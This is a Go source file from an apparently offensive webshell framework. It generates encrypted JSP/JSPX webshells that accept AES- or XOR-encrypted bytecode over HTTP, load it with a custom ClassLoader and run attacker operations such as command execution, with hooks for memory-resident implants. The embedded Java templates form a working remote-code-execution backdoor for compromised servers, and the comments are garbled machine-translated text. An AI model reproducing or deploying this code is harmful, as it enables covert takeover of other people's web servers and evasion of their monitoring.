package webshell

// carrier_java.go — Java dynamicpayloadofserviceendcarrier（JSP/JSPX）and wire protocol。
//
// andsincehave jsp shell ofareado not：
//   sincehavetemplateto「JS source code」塞to Nashorn engineappeareditappearrun，requiretarget JVM carry JS engine
//   （JDK 15+ alreadyremove Nashorn，onlycanrely jar dependencycontinuelife），andeachsecondaryallneedtransmitwholesegmentsource code。
//   thiscarrieronlyreceive「bytecode + operationname + parameter」，usecustom ClassLoader direct defineClass，
//   reflectioncall forang.Payload.run(op, args)。targetendnotneedneedanyscriptthisengine，alsonotneedneed
//   compileenvironment；payloadcapabilitybyserviceendcompileperioddecideset，changefeatureno needheavynewdeploy shell。
//
// wire format（bigend，allindecryptionofafter）：
//   "FJ1"              3 byte魔count，防止togeneralpassrequest喂entercome
//   u16 + classname          forang.Payload
//   u16 + operationname        exec / info / ping
//   u16 arg countcount
//     each arg：u32 length + UTF-8 byte（commandherecancancarryswitchrow，socannotgetdivide隔符spell）
//   u32 + class byte
//
// carriersideto Class bufferexistin application dousedomain（key=class byteof MD5）：sameonecount shell
// reverserepeatcallwhenwill noteachsecondarycreate ClassLoader，avoidlongrunallowdevice Metaspace buffer慢泄漏。

import (
	"encoding/binary"
	"errors"
	"fmt"
	"strings"
)

// javaWireMagic payload魔count；changemovemustsync carrier templatehereofthreecountbytecompare。
const javaWireMagic = "FJ1"

// javaPayloadClassName andserviceend Java source codeofpackagenameclassnameonecause。
const javaPayloadClassName = "forang.Payload"

// BuildJavaWire groupinstallcarrierrequestbody（brighttext，encryptionby Encoder 负责）。
func BuildJavaWire(className, op string, args []string, class []byte) ([]byte, error) {
	if className == "" || op == "" {
		return nil, errors.New("java wire: classnameandoperationnamecannotisempty")
	}
	if len(class) == 0 {
		return nil, errors.New("java wire: class byteisempty")
	}
	out := make([]byte, 0, 3+2+len(className)+2+len(op)+2+len(class)+16)
	out = append(out, javaWireMagic...)
	out = appendU16(out, len(className))
	out = append(out, className...)
	out = appendU16(out, len(op))
	out = append(out, op...)
	if len(args) > 0xFFFF {
		return nil, errors.New("java wire: parameterpassedmultiple")
	}
	out = appendU16(out, len(args))
	for _, a := range args {
		out = appendU32(out, len(a))
		out = append(out, a...)
	}
	out = appendU32(out, len(class))
	out = append(out, class...)
	return out, nil
}

// ParseJavaWire reverseparse，supplytestandaudituseuse（carriersideis Java implementofsame款parse）。
func ParseJavaWire(b []byte) (className, op string, args []string, class []byte, err error) {
	if len(b) < 3 || string(b[:3]) != javaWireMagic {
		return "", "", nil, nil, errors.New("java wire: 魔countnot符")
	}
	p := 3
	className, err = readU16Str(b, &p)
	if err != nil {
		return
	}
	op, err = readU16Str(b, &p)
	if err != nil {
		return
	}
	argc, err := readU16(b, &p)
	if err != nil {
		return
	}
	args = make([]string, 0, argc)
	for i := 0; i < argc; i++ {
		var s string
		s, err = readU32Str(b, &p)
		if err != nil {
			return
		}
		args = append(args, s)
	}
	class, err = readU32Bytes(b, &p)
	return
}

func appendU16(b []byte, v int) []byte { return binary.BigEndian.AppendUint16(b, uint16(v)) }
func appendU32(b []byte, v int) []byte { return binary.BigEndian.AppendUint32(b, uint32(v)) }

func readU16(b []byte, p *int) (int, error) {
	if *p+2 > len(b) {
		return 0, errors.New("java wire: truncate（u16）")
	}
	v := int(binary.BigEndian.Uint16(b[*p:]))
	*p += 2
	return v, nil
}

func readU16Str(b []byte, p *int) (string, error) {
	n, err := readU16(b, p)
	if err != nil {
		return "", err
	}
	if *p+n > len(b) {
		return "", errors.New("java wire: truncate（characterstring）")
	}
	s := string(b[*p : *p+n])
	*p += n
	return s, nil
}

func readU32Str(b []byte, p *int) (string, error) {
	raw, err := readU32Bytes(b, p)
	if err != nil {
		return "", err
	}
	return string(raw), nil
}

func readU32Bytes(b []byte, p *int) ([]byte, error) {
	if *p+4 > len(b) {
		return nil, errors.New("java wire: truncate（u32）")
	}
	n := int(binary.BigEndian.Uint32(b[*p:]))
	*p += 4
	if n < 0 || *p+n > len(b) {
		return nil, errors.New("java wire: truncate（payload）")
	}
	out := b[*p : *p+n]
	*p += n
	return out, nil
}

// ---------- JSP carriertemplate ----------

// javaCarrierDecl carrierpublictotaldeclaration：wire readdevice + MD5 + ClassLoader。
// putin <%@ page %><%! ... %> here，templatetextthiszerooutput（elsethenresponsesessionmultipleoutputemptywhitebyte）。
const javaCarrierDecl = `<%@ page import="java.util.*,java.lang.reflect.*,java.security.*,javax.crypto.*,javax.crypto.spec.*" %><%!
    static int u16(byte[] d, int[] p) {
        int v = ((d[p[0]] & 0xff) << 8) | (d[p[0] + 1] & 0xff);
        p[0] += 2;
        return v;
    }
    static int u32(byte[] d, int[] p) {
        int v = ((d[p[0]] & 0xff) << 24) | ((d[p[0] + 1] & 0xff) << 16) | ((d[p[0] + 2] & 0xff) << 8) | (d[p[0] + 3] & 0xff);
        p[0] += 4;
        return v;
    }
    static String str(byte[] d, int[] p) throws Exception {
        int n = u16(d, p);
        String s = new String(d, p[0], n, "UTF-8");
        p[0] += n;
        return s;
    }
    static String str32(byte[] d, int[] p) throws Exception {
        int n = u32(d, p);
        String s = new String(d, p[0], n, "UTF-8");
        p[0] += n;
        return s;
    }
    static byte[] bin(byte[] d, int[] p) {
        int n = u32(d, p);
        byte[] b = new byte[n];
        System.arraycopy(d, p[0], b, 0, n);
        p[0] += n;
        return b;
    }
    static String md5(byte[] b) throws Exception {
        byte[] h = MessageDigest.getInstance("MD5").digest(b);
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < h.length; i++) {
            String x = Integer.toHexString(h[i] & 0xff);
            if (x.length() == 1) { sb.append('0'); }
            sb.append(x);
        }
        return sb.toString();
    }
    static class FL extends ClassLoader {
        FL() { super(Thread.currentThread().getContextClassLoader()); }
        Class<?> def(String name, byte[] b) { return defineClass(name, b, 0, b.length); }
    }
%>`

// javaCarrierBody mainbody：read body → decryption（javaCarrierDecrypt injection）→ parse wire → loadexecution。
//
// readrequestbody刻meaningdeclarationbecome java.io.InputStream andnotis javax.servlet.ServletInputStream：
// Tomcat 10 startallowdevice API switchbecome jakarta.servlet，write死 javax typesessionletcarrierin Tomcat 10+
// directcompilefailed。getInputStream() ofreturnvaluein javax / jakarta twoset API belowallcan赋to
// InputStream，usefathertypei.e.cansamewhencompatible。
const javaCarrierBody = `<%try {
    java.io.InputStream in = request.getInputStream();
    java.io.ByteArrayOutputStream bo = new java.io.ByteArrayOutputStream();
    byte[] buf = new byte[8192];
    int n;
    while ((n = in.read(buf)) > 0) { bo.write(buf, 0, n); }
    byte[] d = Base64.getDecoder().decode(bo.toByteArray());
{{DECRYPT}}
    if (d.length < 5 || d[0] != 'F' || d[1] != 'J' || d[2] != '1') { out.print("ERROR:bad wire magic"); return; }
    int[] p = new int[]{3};
    String cn = str(d, p);
    String op = str(d, p);
    int argc = u16(d, p);
    String[] args = new String[argc];
    for (int i = 0; i < argc; i++) { args[i] = str32(d, p); }
    byte[] cb = bin(d, p);

    java.util.Map cache = (java.util.Map) application.getAttribute("__fjm");
    if (cache == null) {
        cache = new java.util.concurrent.ConcurrentHashMap();
        application.setAttribute("__fjm", cache);
    }
    String key = md5(cb);
    Class c = (Class) cache.get(key);
    if (c == null) {
        c = new FL().def(cn, cb);
        cache.put(key, c);
    }
    Method m = c.getMethod("run", new Class[]{String.class, String[].class});
    // to JSP abovebelowtextexchangetopayload：insideexisthorseneedget ServletContext justcanfindto StandardContext。
    // usereflectionprobe，老versionpayloadno attach waywaywhensilentskippassed（towardsaftercompatible）。
    try {
        Method at = c.getMethod("attach", new Class[]{Object.class, Object.class});
        at.invoke(null, new Object[]{request, application});
    } catch (NoSuchMethodException ignore) {}
    Object r = m.invoke(null, new Object[]{op, args});
    out.print(r == null ? "" : r.toString());
} catch (Throwable t) {
    String msg = t.getMessage();
    out.print("ERROR:" + t.getClass().getName() + (msg == null ? "" : ": " + msg));
}%>`

// threetypedecryptionfragment。key sendgeneratemustand encoders.go completefullonecause：
//
//	aes: md5(password) hex[:16] of ASCII byte，dois key and iv
//	xor: md5(password+"godzilla") hex[:16] of ASCII byte，循环异or
const (
	javaDecryptRaw = ``
	javaDecryptAes = `    String k = md5("{{PASSWORD}}".getBytes("UTF-8")).substring(0, 16);
    byte[] kb = k.getBytes("UTF-8");
    Cipher ci = Cipher.getInstance("AES/CBC/PKCS5Padding");
    ci.init(Cipher.DECRYPT_MODE, new SecretKeySpec(kb, "AES"), new IvParameterSpec(kb));
    d = ci.doFinal(d);`
	javaDecryptXor = `    String k = md5("{{PASSWORD}}godzilla".getBytes("UTF-8")).substring(0, 16);
    byte[] kb = k.getBytes("UTF-8");
    for (int i = 0; i < d.length; i++) { d[i] = (byte) (d[i] ^ kb[i % 16]); }`
)

// GenerateJavaCarrier generate Java dynamicpayloadof JSP/JSPX carriersource code。
// onlyhave jsp/jspx havemeaningmeaning：bytecodeloaddependency java.*，asp/aspx/php nothiscapability。
func GenerateJavaCarrier(scriptType, encoder, password string) (string, error) {
	return GenerateJavaCarrierOpts(scriptType, encoder, password, GateOpts{})
}

// GenerateJavaCarrierOpts generate + Header Gate。
func GenerateJavaCarrierOpts(scriptType, encoder, password string, gate GateOpts) (string, error) {
	var dec string
	switch encoder {
	case "raw", "":
		dec = javaDecryptRaw
	case "aes":
		dec = javaDecryptAes
	case "xor":
		dec = javaDecryptXor
	default:
		return "", fmt.Errorf("java carriernotsupport %s encryption（support raw/aes/xor）", encoder)
	}
	if scriptType != "jsp" && scriptType != "jspx" {
		return "", fmt.Errorf("java carrieronlysupport jsp/jspx（receiveto %s）", scriptType)
	}
	if strings.TrimSpace(password) == "" {
		return "", errors.New("java carrierneedneedconnectionpassword")
	}
	body := strings.ReplaceAll(javaCarrierBody, "{{DECRYPT}}", dec)
	body = strings.ReplaceAll(body, "{{PASSWORD}}", escapeJavaString(password))
	code := javaCarrierDecl + body
	if scriptType == "jspx" {
		code = jspxWrap(code)
	}
	if gp := strings.TrimRight(gatePrefix(scriptType, gate), "\n"); gp != "" {
		// gate fragment末tailofswitchrowsessioninresponseheremultipleoutputonecountemptyrow，remove
		code = gp + code
	}
	return code, nil
}

// escapeJavaString topassword塞enter Java characterstringcharacterfacevolumefrontdoconvertmeaning。
// sincehavetemplatedirectcharacterstringreplaceswitch，passwordherecarryintroducenumber/reverse斜杠thensessioncompilefailed——thishere修drop。
func escapeJavaString(s string) string {
	var b strings.Builder
	for _, r := range s {
		switch r {
		case '\\':
			b.WriteString(`\\`)
		case '"':
			b.WriteString(`\"`)
		case '\n':
			b.WriteString(`\n`)
		case '\r':
			b.WriteString(`\r`)
		case '\t':
			b.WriteString(`\t`)
		default:
			b.WriteRune(r)
		}
	}
	return b.String()
}
